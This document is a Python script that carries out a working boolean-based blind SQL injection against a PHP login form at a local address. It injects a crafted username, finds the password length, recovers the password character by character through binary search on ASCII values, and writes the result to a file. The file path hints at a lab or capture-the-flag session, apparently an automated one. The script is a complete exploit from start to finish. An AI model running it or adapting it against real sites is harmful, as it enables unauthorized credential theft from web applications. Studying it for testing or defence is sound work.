import urllib.request
import urllib.parse
import json
import sys

URL = "http://127.0.0.1:32812/index.php"

def query(condition):
    """Send blind SQLi query, return True if response contains 'password' (TRUE oracle)"""
    username = "admin' AND (" + condition + ")#"
    data = urllib.parse.urlencode({
        "username": username,
        "password": "x",
        "submit": "submit"
    }).encode()
    req = urllib.request.Request(URL, data=data, method="POST")
    req.add_header("Content-Type", "application/x-www-form-urlencoded")
    try:
        with urllib.request.urlopen(req, timeout=10) as resp:
            body = resp.read().decode()
            # TRUE = "password" (rows returned), FALSE = "username" (no rows)
            return '"password"' in body
    except Exception as e:
        print(f"[ERR] {e}", file=sys.stderr)
        return False

# Step 1: Determine password length
print("[*] Determining password length...")
length = 0
for i in range(1, 100):
    if query(f"LENGTH(password)={i}"):
        length = i
        break
    # Early exit: if LENGTH > i is false, length < i
    if not query(f"LENGTH(password)>{i}"):
        # length <= i, check exact
        if query(f"LENGTH(password)={i}"):
            length = i
        break
    if i % 10 == 0:
        print(f"  [.] tested up to length {i}")

if length == 0:
    print("[!] Could not determine length, trying binary search...")
    lo, hi = 1, 128
    while lo <= hi:
        mid = (lo + hi) // 2
        if query(f"LENGTH(password)={mid}"):
            length = mid
            break
        if query(f"LENGTH(password)<{mid}"):
            hi = mid - 1
        else:
            lo = mid + 1
    if length == 0:
        length = lo  # best guess

print(f"[+] Password length: {length}")

# Step 2: Extract each character
password = ""
print(f"[*] Extracting {length} characters...")
for pos in range(1, length + 1):
    lo, hi = 1, 127
    char_val = 0
    while lo <= hi:
        mid = (lo + hi) // 2
        if query(f"ASCII(SUBSTRING(password,{pos},1))={mid}"):
            char_val = mid
            break
        if query(f"ASCII(SUBSTRING(password,{pos},1))<{mid}"):
            hi = mid - 1
        else:
            lo = mid + 1
    if char_val == 0:
        char_val = lo  # fallback
    password += chr(char_val)
    sys.stdout.write(f"\r[*] Position {pos}/{length}: {chr(char_val)} (ASCII {char_val}) -> {password}")
    sys.stdout.flush()

print(f"\n[+] Extracted password: {password}")
print(f"[+] Password length: {len(password)}")

# Write result to file
with open("/home/djx/yakit-projects/aispace/5648_session_20261209_55644/extracted_password.txt", "w") as f:
    f.write(password)
print("[+] Saved to extracted_password.txt")
